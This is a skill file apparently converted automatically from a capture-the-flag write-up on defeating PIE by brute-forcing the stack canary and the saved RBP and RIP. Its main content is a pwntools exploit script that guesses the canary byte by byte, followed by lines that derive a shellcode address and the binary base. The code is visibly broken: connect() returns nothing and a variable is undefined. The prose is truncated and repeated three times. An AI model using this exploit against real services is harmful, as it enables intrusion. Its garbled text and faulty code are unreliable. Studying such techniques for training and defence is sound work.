---
id: challenge-bf-addresses-in-the-stack-a32b99
name: BF Addresses in the Stack
description: In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the 
category: pwn
triggers: [bf addresses in the stack, rop, unknown, addresses, stack]
tools: [python, pwntools, checksec, objdump]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-febe506034b0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# BF Addresses in the Stack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-febe506034b0.json` (`TECH-12DDB464B8D8EA7E`)
**Source validation:** `imported`

## When to use

- BF Addresses in the Stack
- rop
- Unknown

## Steps

### 1. Brute-Force Addresses

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
from pwn import *

def connect():
    r = remote("localhost", 8788)

def get_bf(base):
    canary = ""
    guess = 0x0
    base += canary

    while len(canary) < 8:
        while guess != 0xff:
            r = connect()

            r.recvuntil("Username: ")
            r.send(base + chr(guess))

            if "SOME OUTPUT" in r.clean():
                print "Guessed correct byte:", format(guess, '02x')
                canary += chr(guess)
                base += chr(guess)
                guess = 0x0
                r.close()
                break
            else:
                guess += 1
                r.close()

    print "FOUND:\\x" + '\\x'.join("{:02x}".format(ord(c)) for c in canary)
    return base
    
# CANARY BF HERE
canary_offset = 1176
base = "A" * canary_offset
print("Brute-Forcing canary")
base_canary = get_bf(base) #Get yunk data + canary
CANARY = u64(base_can[len(base_canary)-8:]) #Get the canary

# PIE BF FROM HERE
print("Brute-Forcing RBP")
base_canary_rbp = get_bf(base_canary)
RBP = u64(base_canary_rbp[len(base_canary_rbp)-8:])
print("Brute-Forcing RIP")
base_canary_rbp_rip = get_bf(base_canary_rbp)
RIP = u64(base_canary_rbp_rip[len(base_canary_rbp_rip)-8:])
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

### 2. Brute-Force Addresses (command 2)

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
INI_SHELLCODE = RBP - 1152
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

### 3. Brute-Force Addresses (command 3)

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
elf.address = RIP - (RIP & 0xfff)
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

## Placeholders to review

`SOME`, `OUTPUT`, `FOUND`, `CANARY`, `HERE`, `PIE`, `FROM`, `RBP`, `RIP`, `INI_SHELLCODE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
